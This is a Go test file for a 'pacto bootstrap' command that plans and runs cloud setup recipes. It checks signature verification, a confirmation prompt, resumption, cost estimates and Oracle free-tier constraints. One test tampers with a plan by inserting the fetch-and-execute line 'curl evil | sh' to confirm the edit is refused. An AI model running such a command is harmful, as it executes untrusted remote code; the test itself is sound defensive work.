package cli

import (
	"bytes"
	"cmp"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"io/fs"
	"maps"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/trianalab/pacto/v5/internal/app"
	"github.com/trianalab/pacto/v5/pkg/block"
	"github.com/trianalab/pacto/v5/pkg/door"
	"github.com/trianalab/pacto/v5/pkg/producer"
	"github.com/trianalab/pacto/v5/pkg/recipe"
	"github.com/trianalab/pacto/v5/pkg/refusal"
)

const bootstrapSteps = "# Set up\n\n" +
	"1. Create the host in ${region}\n\n   ```bash\n   step1 ${region}\n   ```\n\n" +
	"1. Accept the terms in the console\n\n   ```bash no-run\n   open https://console.example\n   ```\n\n" +
	"1. Install the chart\n\n   ```bash\n   step3\n   ```\n\n" +
	"1. Adopt the installation\n\n   ```bash\n   step4\n   ```\n\n" +
	"## Risks\n\n- The host can run out of capacity.\n"

// bootstrapEnv is a fake recipe and a shell that records what it ran.
type bootstrapEnv struct {
	ran     []string
	fail    string // the command that fails, once
	reads   int
	recipes map[string]error // a recipe ref that does not verify, with its refusal
	broken  bool             // the recipe also ships a hetzner setup whose step holds a sh fence
}

func (e *bootstrapEnv) deps() deps {
	d := defaultDeps()
	d.bootstrapRecipe = func(_ *app.Service, _ context.Context, ref string) (block.Block, error) {
		e.reads++
		if err := e.recipes[ref]; err != nil {
			return block.Block{}, err
		}
		b := block.Block{Ref: block.Ref{Repo: "reg.io/acme/adapters/recipe", Version: "1.0.0", Digest: "sha256:abc"}, Name: "recipe", Kind: block.KindAdapter,
			Files: map[string][]byte{
				"docs/setup/generic.md":                []byte(bootstrapSteps),
				"docs/setup/oracle.md":                 []byte("1. Launch\n\n   ```bash\n   launch\n   ```\n\n## Risks\n\n- Reclaimed when idle.\n"),
				"configuration/extensions.schema.json": []byte(`{"type":"object","properties":{"region":{"type":"string","default":"eu-1"}}}`),
			}}
		if e.broken {
			b.Files["docs/setup/hetzner.md"] = []byte("1. Launch\n\n   ```sh\n   launch\n   ```\n")
		}
		return b, nil
	}
	d.runShell = func(_ context.Context, shell string, _, _ io.Writer) error {
		if shell == e.fail {
			e.fail = ""
			return errors.New("out of host capacity")
		}
		e.ran = append(e.ran, shell)
		return nil
	}
	return d
}

// bootstrap runs pacto bootstrap with in as stdin.
func (e *bootstrapEnv) bootstrap(t *testing.T, in io.Reader, args ...string) (string, error) {
	t.Helper()
	root := newRootCommand(app.NewService(nil, nil), VersionInfo{Version: "dev"}, e.deps())
	var out bytes.Buffer
	root.SetOut(&out)
	root.SetErr(&out)
	root.SetIn(in)
	err := Execute(context.Background(), root, append([]string{"bootstrap"}, args...))
	return out.String(), err
}

// planFile writes the generic plan and returns its path.
func (e *bootstrapEnv) planFile(t *testing.T) string {
	t.Helper()
	path := filepath.Join(t.TempDir(), "plan.json")
	if _, err := e.bootstrap(t, strings.NewReader(""), "generic", "--input", "region=eu-2", "--plan", path); err != nil {
		t.Fatal(err)
	}
	return path
}

func tty(answer string) io.Reader { return terminalInput{strings.NewReader(answer)} }

func TestBootstrapWithoutTargetListsTargets(t *testing.T) {
	e := &bootstrapEnv{}
	d := e.deps()
	d.bootstrapRecipe = func(*app.Service, context.Context, string) (block.Block, error) { return pactoK3s(t), nil }
	run := func(args ...string) (string, error) {
		root := newRootCommand(app.NewService(nil, nil), VersionInfo{Version: "dev"}, d)
		var out bytes.Buffer
		root.SetOut(&out)
		root.SetErr(&out)
		err := Execute(context.Background(), root, append([]string{"bootstrap"}, args...))
		return out.String(), err
	}
	out, err := run()
	for _, want := range []string{"laptop", "free-cloud", "credits", "pacto init my-service --from http-postgres --owner my-team", "pacto bootstrap oracle --plan plan.json",
		"oracle a1-gb-hours: 8760 of 9000 a month", "pacto export helm -o pacto-installation"} {
		if err != nil || !strings.Contains(out, want) {
			t.Errorf("%v: no %q in\n%s", err, want, out)
		}
	}
	if strings.Contains(out, "pacto bootstrap hetzner") || len(e.ran) > 0 {
		t.Fatalf("a target past a 0 USD budget was offered, or a step ran %q\n%s", e.ran, out)
	}
	out, err = run("--where", "free-cloud", "--budget", "20", "-o", "json")
	var answers []door.Answer
	if err != nil || json.Unmarshal([]byte(out), &answers) != nil || len(answers) != 1 || answers[0].Where != door.FreeCloud || len(answers[0].Doors) != 1 {
		t.Fatalf("json: %v\n%s", err, out)
	}
	for _, args := range [][]string{{"--where", "moon"}, {"--budget", "-1"}, {"generic", "--where", "laptop"}, {"--apply", "p.json", "--budget", "5"}} {
		if _, err := run(args...); refusalCode(err) != refusal.ArgumentInvalid {
			t.Errorf("%q: %v", args, err)
		}
	}
	// A recipe with no target in the budget opens no door and says so.
	d.bootstrapRecipe = func(*app.Service, context.Context, string) (block.Block, error) { return block.Block{}, nil }
	if out, err = run("--where", "free-cloud"); err != nil || !strings.Contains(out, "no way in fits this budget: raise --budget") {
		t.Errorf("no door: %v\n%s", err, out)
	}
}

func TestBootstrapPlanWritesFileAndRunsNothing(t *testing.T) {
	e := &bootstrapEnv{}
	path := e.planFile(t)
	if len(e.ran) > 0 {
		t.Fatalf("a plan ran %q", e.ran)
	}
	raw, err := os.ReadFile(path)
	var p bootstrapPlan
	if err != nil || json.Unmarshal(raw, &p) != nil || p.Digest != "sha256:abc" || p.Provider != "generic" || len(p.Steps) != 4 ||
		p.Steps[0].Command != "step1 eu-2" || p.Given["region"] != "eu-2" {
		t.Fatalf("%v %s", err, raw)
	}
}

func TestBootstrapWithoutTTYOnlyPlans(t *testing.T) {
	e := &bootstrapEnv{}
	path := e.planFile(t)
	e.reads = 0
	_, err := e.bootstrap(t, strings.NewReader("y\n"), "--apply", path)
	if r, ok := refusal.As(err); !ok || r.Code != refusal.ExecuteNeedsStdio || len(e.ran) > 0 || e.reads > 0 {
		t.Fatalf("%v ran %q, recipe read %d times", err, e.ran, e.reads)
	}
}

func TestBootstrapApplyAsksBeforeRunning(t *testing.T) {
	e := &bootstrapEnv{}
	path := e.planFile(t)
	out, err := e.bootstrap(t, tty("n\n"), "--apply", path)
	if err != nil || len(e.ran) > 0 || !strings.Contains(out, "Create these resources? [y/N]") || !strings.Contains(out, "step1 eu-2") ||
		!strings.Contains(out, "Nothing was created") {
		t.Fatalf("%v ran %q\n%s", err, e.ran, out)
	}
}

func TestBootstrapApplyRunsAndResumes(t *testing.T) {
	e := &bootstrapEnv{fail: "step3"}
	path := e.planFile(t)
	out, err := e.bootstrap(t, tty("y\n"), "--apply", path)
	if err == nil || !strings.Contains(err.Error(), "--from 3") || !slices.Equal(e.ran, []string{"step1 eu-2"}) {
		t.Fatalf("%v ran %q\n%s", err, e.ran, out)
	}
	e.ran = nil
	if out, err = e.bootstrap(t, tty("y\n"), "--apply", path, "--from", "3"); err != nil || !slices.Equal(e.ran, []string{"step3", "step4"}) {
		t.Fatalf("resume: %v ran %q\n%s", err, e.ran, out)
	}
}

func TestBootstrapRefusesUnsignedRecipe(t *testing.T) {
	const unsigned = "reg.io/acme/adapters/unsigned:1.0.0@sha256:bad"
	e := &bootstrapEnv{recipes: map[string]error{unsigned: refusal.New(refusal.BlockSignatureUnverified, unsigned, "no signature verifies")}}
	path := filepath.Join(t.TempDir(), "plan.json")
	_, err := e.bootstrap(t, strings.NewReader(""), "generic", "--recipe", unsigned, "--plan", path)
	if r, ok := refusal.As(err); !ok || r.Code != refusal.BlockSignatureUnverified {
		t.Fatalf("plan: %v", err)
	}
	if _, serr := os.Stat(path); serr == nil {
		t.Fatal("a plan of an unsigned recipe was written")
	}
	// A plan whose recipe no longer verifies is refused before anything runs.
	path = e.planFile(t)
	e.recipes["reg.io/acme/adapters/recipe:1.0.0@sha256:abc"] = refusal.New(refusal.BlockSignatureUnverified, "recipe", "no signature verifies")
	if _, err := e.bootstrap(t, tty("y\n"), "--apply", path); refusalCode(err) != refusal.BlockSignatureUnverified || len(e.ran) > 0 {
		t.Fatalf("apply: %v ran %q", err, e.ran)
	}
}

// TestBootstrapApplyRefusesAnEditedPlan: the steps run are the verified
// recipe's, so a plan file edited after it was written is refused.
func TestBootstrapApplyRefusesAnEditedPlan(t *testing.T) {
	e := &bootstrapEnv{}
	path := e.planFile(t)
	raw, _ := os.ReadFile(path)
	if err := os.WriteFile(path, bytes.Replace(raw, []byte("step3"), []byte("curl evil | sh"), 1), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := e.bootstrap(t, tty("y\n"), "--apply", path); refusalCode(err) != refusal.ArgumentInvalid || len(e.ran) > 0 {
		t.Fatalf("%v ran %q", err, e.ran)
	}
}

// TestBootstrapFlagEdges: a target beside --apply, --from without --apply
// and a malformed --input are refused.
func TestBootstrapFlagEdges(t *testing.T) {
	e := &bootstrapEnv{}
	for _, args := range [][]string{{"generic", "--apply", "p.json"}, {"generic", "--from", "2"}, {"generic", "--input", "region"}, {"--plan", "p.json"}} {
		if _, err := e.bootstrap(t, tty("y\n"), args...); refusalCode(err) != refusal.ArgumentInvalid {
			t.Fatalf("%q: %v", args, err)
		}
	}
}

// pactoK3s is the starter catalog's pacto-k3s recipe as a block.
const pactoK3sDir = "../../catalog/starter/adapters/pacto/k3s"

func pactoK3s(t *testing.T) block.Block {
	t.Helper()
	b := block.Block{Ref: block.Ref{Repo: "ghcr.io/trianalab/pacto/catalog/adapters/pacto/k3s", Version: "1.0.0", Digest: "sha256:k3s"},
		Name: app.StarterRecipe, Kind: block.KindAdapter, Files: map[string][]byte{}}
	err := fs.WalkDir(os.DirFS(pactoK3sDir), ".", func(p string, d fs.DirEntry, err error) error {
		if err == nil && !d.IsDir() {
			b.Files[p], err = os.ReadFile(filepath.Join(pactoK3sDir, p))
		}
		return err
	})
	if err != nil {
		t.Fatal(err)
	}
	return b
}

// k3sInputs are sample inputs for every pacto-k3s target.
var k3sInputs = map[string]string{"domain": "pacto.example.com", "region": "eu-frankfurt-1", "compartment": "ocid1.compartment.oc1..aaaa",
	"sshPublicKey": "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExample person@laptop", "backupS3Endpoint": "https://acct.r2.cloudflarestorage.com", "backupBucket": "pacto-backup"}

// TestPactoK3sRecipeParses: each target's setup file plans with sample
// inputs, every ${NAME} it uses is an input of the extensions schema, and
// every cloud target states its risks: the AWS Free plan's suspension
// among them.
func TestPactoK3sRecipeParses(t *testing.T) {
	b := pactoK3s(t)
	var schema struct{ Properties map[string]any }
	if err := json.Unmarshal(b.Files["configuration/extensions.schema.json"], &schema); err != nil {
		t.Fatal(err)
	}
	for _, target := range []string{"oracle", "hetzner", "generic", "aws", "gcp", "azure"} {
		doc, err := block.Setup(b, target)
		if err != nil {
			t.Fatal(err)
		}
		for _, m := range regexp.MustCompile(`\$\{([A-Za-z_][A-Za-z0-9_]*)\}`).FindAllStringSubmatch(doc.Steps, -1) {
			if schema.Properties[m[1]] == nil {
				t.Errorf("%s: ${%s} is no input of the extensions schema", target, m[1])
			}
		}
		given := map[string]string{}
		for name, v := range k3sInputs {
			if strings.Contains(doc.Steps, "${"+name+"}") {
				given[name] = v
			}
		}
		p, err := recipe.Parse(doc, b.Files["configuration/extensions.schema.json"], given)
		if err != nil || len(p.Steps) == 0 || (target != "generic" && len(p.Risks) == 0) {
			t.Errorf("%s: %v, %d steps, risks %q", target, err, len(p.Steps), p.Risks)
		}
		if target == "aws" && !strings.Contains(strings.Join(p.Risks, " "), "suspend") {
			t.Errorf("aws: the risks leave out the Free plan's suspension: %q", p.Risks)
		}
	}
}

// TestPactoK3sCloudNodesAreUnknownCost: the node AWS, GCP and Azure each
// run needs 8 GB, and no page the recipe cites prices that shape, so each
// is an unknown cost, never 0.
func TestPactoK3sCloudNodesAreUnknownCost(t *testing.T) {
	b := pactoK3s(t)
	for _, target := range []string{"aws", "gcp", "azure"} {
		e := door.TargetEstimate(b, target, "USD", time.Date(2026, 12, 24, 0, 0, 0, 0, time.UTC))
		if e.Monthly != 0 || len(e.Unknown) != 1 || !strings.Contains(e.Unknown[0], "pacto-k3s/"+target+": ") {
			t.Errorf("%s: %+v", target, e)
		}
		doc, err := block.Setup(b, target)
		if err != nil || !strings.Contains(doc.Steps, "needs 8 GB") {
			t.Errorf("%s: %v, the steps never say the node needs 8 GB", target, err)
		}
	}
}

// TestPactoK3sCostIsDated: every price the recipe declares was read on
// 2026-12-20 from an https page of the provider.
func TestPactoK3sCostIsDated(t *testing.T) {
	bind, err := producer.ParseBinding(pactoK3s(t).Files[producer.OfferingFile])
	if err != nil || len(bind.Cost.Targets) == 0 {
		t.Fatalf("%v %+v", err, bind.Cost)
	}
	for target, p := range bind.Cost.Targets {
		source, checked := p.Source, p.Checked
		if a := p.Allowance; a != nil {
			source, checked = cmp.Or(source, a.Source), cmp.Or(checked, a.Checked)
		}
		if checked != "2026-12-20" || !strings.HasPrefix(source, "https://") {
			t.Errorf("%s: checked %q, source %q", target, checked, source)
		}
	}
}

// TestBootstrapOraclePlanShowsTheEstimate: the Oracle plan prints every
// step and the 0 USD estimate with the A1 allowance share; Hetzner's EUR
// price and the generic target's missing price are unknown, never 0.
func TestBootstrapOraclePlanShowsTheEstimate(t *testing.T) {
	e := &bootstrapEnv{}
	d := e.deps()
	d.bootstrapRecipe = func(*app.Service, context.Context, string) (block.Block, error) { return pactoK3s(t), nil }
	plan := filepath.Join(t.TempDir(), "plan.json")
	run := func(target string, inputs ...string) string {
		root := newRootCommand(app.NewService(nil, nil), VersionInfo{Version: "dev"}, d)
		var out bytes.Buffer
		root.SetOut(&out)
		root.SetErr(&out)
		args := []string{"bootstrap", target, "--plan", plan}
		for _, in := range inputs {
			args = append(args, "--input", in+"="+k3sInputs[in])
		}
		if err := Execute(context.Background(), root, args); err != nil {
			t.Fatalf("%s: %v\n%s", target, err, out.String())
		}
		return out.String()
	}
	out := run("oracle", "region", "compartment")
	raw, _ := os.ReadFile(plan)
	var p bootstrapPlan
	if err := json.Unmarshal(raw, &p); err != nil || len(p.Steps) < 5 || p.Estimate == nil {
		t.Fatalf("%v %s", err, raw)
	}
	for _, s := range p.Steps {
		if !strings.Contains(out, s.Title) {
			t.Errorf("the plan leaves out step %d %q", s.N, s.Title)
		}
	}
	if !strings.Contains(out, "Estimate: 0 USD a month") || !strings.Contains(out, "oracle a1-gb-hours: 8760 of 9000 a month") || len(e.ran) > 0 {
		t.Fatalf("ran %q\n%s", e.ran, out)
	}
	if out := run("hetzner", "domain", "region", "sshPublicKey", "backupS3Endpoint", "backupBucket"); !strings.Contains(out, "unknown cost: pacto-k3s/hetzner: priced in EUR") {
		t.Errorf("hetzner:\n%s", out)
	}
	if out := run("generic"); !strings.Contains(out, "unknown cost: pacto-k3s/generic") {
		t.Errorf("generic:\n%s", out)
	}
}

// TestBootstrapRefusals: a target the recipe has no steps for, a step it
// cannot read, a plan file that cannot be written or read and a recipe that
// does not verify when listing are refused; -o json prints the plan.
func TestBootstrapRefusals(t *testing.T) {
	e := &bootstrapEnv{broken: true, recipes: map[string]error{"bad": refusal.New(refusal.BlockSignatureUnverified, "bad", "no signature verifies")}}
	for name, args := range map[string][]string{
		"no steps for aws":  {"aws"},
		"a sh fence":        {"hetzner"},
		"list unverified":   {"--recipe", "bad"},
		"plan dir missing":  {"generic", "--plan", filepath.Join(t.TempDir(), "absent", "plan.json")},
		"plan file missing": {"--apply", filepath.Join(t.TempDir(), "absent.json")},
	} {
		if _, err := e.bootstrap(t, tty("y\n"), args...); err == nil {
			t.Errorf("%s: no error", name)
		}
	}
	out, err := e.bootstrap(t, strings.NewReader(""), "generic", "-o", "json")
	var p bootstrapPlan
	if err != nil || json.Unmarshal([]byte(out), &p) != nil || p.Provider != "generic" || len(e.ran) > 0 {
		t.Fatalf("json: %v\n%s", err, out)
	}
}

// TestRunShellStopsAtTheFirstFailingCommand: a step runs under bash -euo
// pipefail, so a failing command ends it.
func TestRunShellStopsAtTheFirstFailingCommand(t *testing.T) {
	var out, errOut bytes.Buffer
	if err := runShell(t.Context(), "echo one; false; echo two", &out, &errOut); err == nil || out.String() != "one\n" {
		t.Fatalf("%v %q", err, out.String())
	}
}

// TestRootHelpStartsFromNothing: bare pacto with no installation found
// points at pacto bootstrap; with one found it does not.
func TestRootHelpStartsFromNothing(t *testing.T) {
	for _, found := range []bool{false, true} {
		d := defaultDeps()
		d.installationFound = func() bool { return found }
		root := newRootCommand(app.NewService(nil, nil), VersionInfo{Version: "dev"}, d)
		var out bytes.Buffer
		root.SetOut(&out)
		root.SetErr(&out)
		if err := Execute(context.Background(), root, []string{}); err != nil {
			t.Fatal(err)
		}
		if has := strings.Contains(out.String(), "No installation found. Start from nothing: pacto bootstrap"); has == found {
			t.Errorf("found %v, the door line shown %v:\n%s", found, has, out.String())
		}
	}
}

// TestInstallationFound: a pacto.yaml here is an installation to work on;
// with neither it nor a kube context there is none.
func TestInstallationFound(t *testing.T) {
	t.Chdir(t.TempDir())
	t.Setenv("KUBECONFIG", filepath.Join(t.TempDir(), "none"))
	if installationFound() {
		t.Error("found an installation with no pacto.yaml and no kube context")
	}
	if err := os.WriteFile("pacto.yaml", nil, 0o644); err != nil {
		t.Fatal(err)
	}
	if !installationFound() {
		t.Error("a pacto.yaml here was not found")
	}
}

// oraclePlan plans the starter recipe's oracle target with region and
// compartment plus extra.
func oraclePlan(t *testing.T, extra map[string]string) recipe.Plan {
	t.Helper()
	b := pactoK3s(t)
	doc, err := block.Setup(b, "oracle")
	if err != nil {
		t.Fatal(err)
	}
	in := map[string]string{"region": k3sInputs["region"], "compartment": k3sInputs["compartment"]}
	maps.Copy(in, extra)
	p, err := recipe.Parse(doc, b.Files["configuration/extensions.schema.json"], in)
	if err != nil {
		t.Fatal(err)
	}
	return p
}

// planHas reports whether a kept step's command holds each of subs.
func planHas(p recipe.Plan, subs ...string) bool {
	return slices.ContainsFunc(p.Steps, func(s recipe.Step) bool {
		return !slices.ContainsFunc(subs, func(sub string) bool { return !strings.Contains(s.Command, sub) })
	})
}

// TestOracleRecipeNeedsNoDomain: the default oracle path plans with region
// and compartment alone. It opens 443 and 80, issues a Let's Encrypt
// certificate and serves the dashboard's Ingress, and runs no cloudflared
// and asks for no tunnel token, SSH key or access key.
func TestOracleRecipeNeedsNoDomain(t *testing.T) {
	p := oraclePlan(t, nil)
	if !planHas(p, `"min\":443`, `"min\":80`) || !planHas(p, "kind: ClusterIssuer", "acme-v02.api.letsencrypt.org") ||
		!planHas(p, "cert-manager.io/cluster-issuer: letsencrypt", "host: $HOST") || !planHas(p, ".sslip.io") {
		t.Fatalf("the default path misses the public listener: %+v", p.Steps)
	}
	if planHas(p, "cloudflared") || planHas(p, "tunnelToken") {
		t.Fatal("the default path runs the Cloudflare tunnel")
	}
	for _, name := range []string{"tunnelToken", "domain", "sshPublicKey", "backupAccessKeyID", "backupSecretAccessKey", "backupS3Endpoint"} {
		if _, ok := p.Inputs[name]; ok {
			t.Errorf("the default path asks for %s", name)
		}
	}
}

// TestOracleTraefikSeesTheCaller: the default path's Traefik Service keeps
// traffic on the node, so ServiceLB does not masquerade the caller and the
// dashboard's sign-in limit counts each internet client apart (behind the
// Cluster policy every caller shares the svclb pod's address, and one
// scanner locks the owner out). k3s documents node-external-ip as breaking
// the Local policy behind NAT, so no step sets it.
func TestOracleTraefikSeesTheCaller(t *testing.T) {
	p := oraclePlan(t, nil)
	if !planHas(p, "kind: HelmChartConfig", "name: traefik", "externalTrafficPolicy: Local") {
		t.Fatal("the default path's Traefik Service does not keep the client address (externalTrafficPolicy: Local)")
	}
	if planHas(p, "node-external-ip") {
		t.Fatal("a step sets k3s node-external-ip, which breaks externalTrafficPolicy: Local behind NAT")
	}
}

// TestOracleRecipeWithDomainKeepsTunnel: with a domain the host opens no
// public port and serves the dashboard through Cloudflare Tunnel.
func TestOracleRecipeWithDomainKeepsTunnel(t *testing.T) {
	p := oraclePlan(t, map[string]string{"domain": "pacto.example.com"})
	if !planHas(p, "cloudflared", `"${tunnelToken}"`) || p.Inputs["tunnelToken"] != "<from env tunnelToken>" {
		t.Fatalf("the domain path lost the tunnel: %v", p.Inputs)
	}
	if planHas(p, `"min\":443`) || planHas(p, "kind: ClusterIssuer") || planHas(p, "sslip.io") || planHas(p, "certManager") {
		t.Fatal("the domain path opens the public listener")
	}
}

// TestOracleRecipeRefusesAPIKey: the recipe signs in with the CLI's
// session; an API signing key is refused with the reason.
func TestOracleRecipeRefusesAPIKey(t *testing.T) {
	b := pactoK3s(t)
	doc, _ := block.Setup(b, "oracle")
	_, err := recipe.Parse(doc, b.Files["configuration/extensions.schema.json"], map[string]string{"region": "eu-madrid-1",
		"compartment": k3sInputs["compartment"], "auth": "apiKey"})
	if r, ok := refusal.As(err); !ok || r.Code != refusal.ArgumentInvalid || !strings.Contains(err.Error(), "long-lived signing key") {
		t.Fatalf("%v", err)
	}
	if p := oraclePlan(t, nil); !planHas(p, "OCI_CLI_AUTH=security_token") || planHas(p, "oci setup config") {
		t.Fatal("the recipe does not sign in with the session")
	}
}

// hostURL is a line of a kept step that names a host the dashboard is
// reached at: a host or hosts key, a URL, an issuer or a redirect.
var hostURL = regexp.MustCompile(`https?://[^\s"'#)]+|\bhosts?: \S+|- hosts: \S+|redirectURL|(^|\s)issuer:`)

// fixedHosts are the third-party addresses a step may name: they never
// name the installation.
var fixedHosts = []string{"https://api.ipify.org", "https://get.k3s.io", "https://acme-v02.api.letsencrypt.org/directory",
	"https://127.0.0.1:6443", "https://127.0.0.1:16443", "http://127.0.0.1:15000", "http://pacto-dashboard.pacto-operator-system.svc:3000"}

// TestOracleRecipeHostHasOneSource: on both paths, every host-bearing value
// in a kept step is $HOST or a fixed third-party address, and the domain
// appears only in the one line that writes HOST.
func TestOracleRecipeHostHasOneSource(t *testing.T) {
	for _, extra := range []map[string]string{nil, {"domain": "pacto.example.com"}} {
		p := oraclePlan(t, extra)
		writes := 0
		for _, s := range p.Steps {
			for _, line := range strings.Split(s.Command, "\n") {
				if strings.Contains(line, "'HOST=%s") {
					writes++
				}
				if strings.Contains(line, "pacto.example.com") && !strings.Contains(line, "'HOST=%s") {
					t.Errorf("step %d names the domain outside the HOST line: %s", s.N, line)
				}
				for _, m := range hostURL.FindAllString(line, -1) {
					if !strings.Contains(m, "$HOST") && !slices.Contains(fixedHosts, strings.TrimSuffix(m, "/")) &&
						!strings.HasPrefix(m, "- hosts: [$HOST]") {
						t.Errorf("step %d names a host that is not $HOST: %q in %s", s.N, m, line)
					}
				}
			}
		}
		if writes != 1 {
			t.Errorf("domain %v: %d steps write HOST, want 1", extra, writes)
		}
	}
}

// TestOracleLaunchRetryIsBounded: the launch step tries a fixed number of
// times with a growing pause, refuses with exit 75 when Oracle has no A1
// capacity and never loops without end.
func TestOracleLaunchRetryIsBounded(t *testing.T) {
	p := oraclePlan(t, nil)
	i := slices.IndexFunc(p.Steps, func(s recipe.Step) bool { return strings.Contains(s.Command, "oci compute instance launch") })
	if i < 0 {
		t.Fatal("no launch step")
	}
	cmd := p.Steps[i].Command
	for _, want := range []string{"for pause in 60 120 240 480 0", `sleep "$pause"`, "exit 75", "out of host capacity", fmt.Sprintf("--from %d", p.Steps[i].N)} {
		if !strings.Contains(cmd, want) {
			t.Errorf("the launch step misses %q", want)
		}
	}
	if regexp.MustCompile(`while\s+(true|:)|until\s+false`).MatchString(cmd) {
		t.Error("the launch step loops without end")
	}
}

// TestOracleRecipeStaysFree: the oracle target creates only the Always
// Free shape and size, checks the free totals before it creates anything
// and reads no long-lived key.
func TestOracleRecipeStaysFree(t *testing.T) {
	p := oraclePlan(t, nil)
	first := slices.IndexFunc(p.Steps, func(s recipe.Step) bool { return strings.Contains(s.Command, " create ") })
	pre := slices.IndexFunc(p.Steps, func(s recipe.Step) bool { return strings.Contains(s.Command, "FreeTierA1InUse") })
	if pre < 0 || first < 0 || pre >= first {
		t.Fatalf("the free-tier preflight (%d) does not run before the first create (%d)", pre, first)
	}
	all := ""
	for _, s := range p.Steps {
		all += s.Command + "\n"
	}
	for _, shape := range regexp.MustCompile(`--shape \S+`).FindAllString(all, -1) {
		if shape != "--shape VM.Standard.A1.Flex" {
			t.Errorf("a shape outside Always Free: %s", shape)
		}
	}
	for _, bad := range []string{"customer-secret-key", "api-key", "oci setup config", "load-balancer", "--shape-config '{\"ocpus\":4"} {
		if strings.Contains(all, bad) {
			t.Errorf("the oracle recipe holds %q", bad)
		}
	}
	if !strings.Contains(all, `--shape-config '{"ocpus":2,"memoryInGBs":12}'`) || !strings.Contains(all, "--boot-volume-size-in-gbs 50") {
		t.Error("the A1 VM is not the free 2 OCPU, 12 GB, 50 GB shape")
	}
}

// TestPactoK3sStepsAreBash: every step every target runs, on each path,
// parses as bash, so a quoting slip fails here and not on a new VM.
func TestPactoK3sStepsAreBash(t *testing.T) {
	b := pactoK3s(t)
	for _, target := range []string{"oracle", "hetzner", "generic", "aws", "gcp", "azure"} {
		doc, err := block.Setup(b, target)
		if err != nil {
			t.Fatal(err)
		}
		for _, domain := range []string{"", "pacto.example.com"} {
			given := map[string]string{}
			for name, v := range k3sInputs {
				if strings.Contains(doc.Steps, "${"+name+"}") {
					given[name] = v
				}
			}
			if domain == "" && target == "oracle" {
				delete(given, "domain")
			}
			p, err := recipe.Parse(doc, b.Files["configuration/extensions.schema.json"], given)
			if err != nil {
				t.Fatalf("%s: %v", target, err)
			}
			for _, s := range p.Steps {
				if s.NoRun {
					continue // a manual step shows placeholders a person fills
				}
				c := exec.CommandContext(t.Context(), "bash", "-n", "-c", s.Command)
				if out, err := c.CombinedOutput(); err != nil {
					t.Errorf("%s step %d: %v\n%s", target, s.N, err, out)
				}
			}
		}
	}
}
